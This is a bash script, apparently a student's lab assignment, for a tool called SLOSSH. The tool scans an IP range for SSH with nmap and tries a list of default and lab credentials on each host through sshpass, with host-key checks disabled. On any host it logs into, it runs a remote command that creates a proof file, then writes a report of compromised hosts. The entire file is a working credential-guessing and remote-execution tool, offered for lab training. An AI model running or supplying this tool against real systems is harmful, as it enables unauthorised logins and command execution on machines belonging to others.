#!/bin/bash
# ==============================================================================
# Project: SLOSSH - Network Research Final Project (NX201)
# Institution: Cyberium Simulator
# Student Name: Avner Mori
# Student ID: s10
# Module / Unit: NX201 - Network Research
# Lecturer Name: ____________________   (fill in if your lecturer requires it)
# ==============================================================================
# SLOSSH - automated SSH assessment tool.
# It scans a range for SSH, tests credentials, and - on a real login - runs one
# command without an interactive shell and checks it actually ran.
# LAB USE ONLY. Run only against the isolated training network.
# ==============================================================================

# Function to display the help menu (-h)
show_help() {
    echo "=================================================="
    echo " SLOSSH - Automated SSH Assessment Tool"
    echo "=================================================="
    echo " Usage: ./Slossh.sh [IP Range / Subnet]"
    echo " Example: ./Slossh.sh 172.10.10.0/28"
    echo "          ./Slossh.sh 172.10.10.1-11"
    echo " Options:"
    echo "   -h     Show this help menu and exit"
    echo "=================================================="
    exit 0
}

# Check if help requested or argument is missing
if [[ "$1" == "-h" || -z "$1" ]]; then
    show_help
fi

TARGET_SCOPE="$1"

# Function to validate IPv4 format and octet ranges (0-255)
validate_ipv4() {
    local ip="$1"
    local IFS='.'
    local -a octets=($ip)

    # Must contain exactly 4 parts
    [[ ${#octets[@]} -eq 4 ]] || return 1

    for octet in "${octets[@]}"; do
        # Must be numeric and disallow leading zeros (e.g. "01" is invalid)
        [[ $octet =~ ^[0-9]+$ ]] || return 1
        [[ $octet =~ ^0[0-9]+$ ]] && return 1
        # Range check 0-255
        (( octet >= 0 && octet <= 255 )) || return 1
    done
    return 0
}

# Validate the target the user gave us (requirement 1.2).
# A target can be a subnet (172.10.10.0/28) or a range (172.10.10.1-11),
# so I take just the base IP (before the "/" or the "-") and check it.
BASE_IP="${TARGET_SCOPE%%/*}"      # drop the /28 part if there is one
BASE_IP="${BASE_IP%%-*}"           # drop the -11 part if there is one
if ! validate_ipv4 "$BASE_IP"; then
    echo "[-] Invalid target: '$TARGET_SCOPE'. Please give a valid IP range or subnet."
    exit 1
fi

echo "[*] Target scope received: $TARGET_SCOPE"

# Built-in credential list for testing.
# The first lines are common weak logins; the rest are the credentials the lab
# gave me for the assessment, so a real login can be demonstrated.
CREDENTIALS=(
    "root:root"
    "admin:admin"
    "user:password"
    "linux_admin26:<lab_password>"
    "cloudops48:<lab_password>"
    "backup_ops82:<lab_password>"
    "devops10:<lab_password>"
    "win_admin46:<lab_password>"
    "soc_analyst84:<lab_password>"
    "it_audit95:<lab_password>"
    "it_support73:<lab_password>"
    "it_infra87:<lab_password>"
    "net_engineer10:<lab_password>"
)

# The command we run on every machine we log into. It drops a proof file and
# prints a marker (SLOSSH_VERIFIED) that we look for to confirm it really ran.
PROOF_FILE="/tmp/slossh_proof.txt"
REMOTE_CMD="touch $PROOF_FILE && echo SLOSSH_VERIFIED"

# SSH options: no interactive shell, password comes from sshpass (so nothing is
# typed), and the two -o flags skip the host-key question (requirement 4.4).
SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=3"

# --- My creativity addition (requirement 06) -------------------------------
# SLOSSH does not trust the login alone. After it logs in it checks that the
# command's marker actually came back, and tells apart two cases:
#   FULL   - login worked AND the command ran (proof file created)
#   LIMITED- login worked but the command was blocked (e.g. a restricted shell)
# It also saves a timestamped report file of exactly what happened on each host.
REPORT_FILE="slossh_report_$(date +%Y%m%d_%H%M%S).txt"
FULL_DETAILS=()
LIMITED_DETAILS=()
# ---------------------------------------------------------------------------

echo "[*] Scanning for hosts exposing SSH port (22)..."
# Scan the network range using nmap for active SSH services
OPEN_HOSTS=$(nmap -p 22 --open -n -T4 "$TARGET_SCOPE" 2>/dev/null | grep "Nmap scan report for" | awk '{print $5}')

if [ -z "$OPEN_HOSTS" ]; then
    echo "[-] No hosts with active SSH service found in the given range."
    exit 1
fi

echo "[+] Active SSH hosts found:"
echo "$OPEN_HOSTS"
echo "--------------------------------------------------"

# Counters
REACHED_COUNT=0     # logins that worked
EXEC_COUNT=0        # hosts where the command really ran

# Iterate over each discovered host
for host in $OPEN_HOSTS; do
    echo "[*] Testing credentials on host: $host"

    HOST_DONE=0
    for cred in "${CREDENTIALS[@]}"; do
        user="${cred%%:*}"
        pass="${cred##*:}"

        # Try to log in and run the command. We capture the output (and errors)
        # so we can check whether the command's marker came back.
        OUTPUT=$(sshpass -p "$pass" ssh $SSH_OPTS "$user@$host" "$REMOTE_CMD" 2>&1)
        STATUS=$?

        if echo "$OUTPUT" | grep -q "SLOSSH_VERIFIED"; then
            # Login worked and the command actually ran
            echo "    [+] SUCCESS! '$user' logged in and command executed on $host"
            REACHED_COUNT=$((REACHED_COUNT + 1))
            EXEC_COUNT=$((EXEC_COUNT + 1))
            FULL_DETAILS+=("$host  user=$user  proof=$PROOF_FILE")
            HOST_DONE=1
            break
        elif [ $STATUS -eq 0 ]; then
            # Login worked but the command did not run (restricted shell)
            echo "    [!] LIMITED: '$user' logged in on $host but the command was blocked"
            REACHED_COUNT=$((REACHED_COUNT + 1))
            LIMITED_DETAILS+=("$host  user=$user  (login only - command blocked)")
            HOST_DONE=1
            break
        fi
        # otherwise this credential failed - try the next one
    done

    if [ $HOST_DONE -eq 0 ]; then
        echo "    [-] All credentials failed for $host"
    fi
done

# Build the report on screen and save it to the timestamped file (creativity).
{
    echo "=================================================="
    echo "            SLOSSH - ASSESSMENT REPORT            "
    echo "=================================================="
    echo " Target Range Scanned   : $TARGET_SCOPE"
    echo " SSH Hosts Found        : $(echo "$OPEN_HOSTS" | wc -l)"
    echo " Logins Succeeded       : $REACHED_COUNT"
    echo " Command Executed (FULL): $EXEC_COUNT"
    echo " Login Only (LIMITED)   : ${#LIMITED_DETAILS[@]}"
    echo "--------------------------------------------------"
    if [ ${#FULL_DETAILS[@]} -gt 0 ]; then
        echo " FULL access (command ran):"
        for line in "${FULL_DETAILS[@]}"; do echo "   - $line"; done
    fi
    if [ ${#LIMITED_DETAILS[@]} -gt 0 ]; then
        echo " LIMITED access (login only):"
        for line in "${LIMITED_DETAILS[@]}"; do echo "   - $line"; done
    fi
    echo "=================================================="
} | tee "$REPORT_FILE"

echo "[*] Report saved to: $REPORT_FILE"
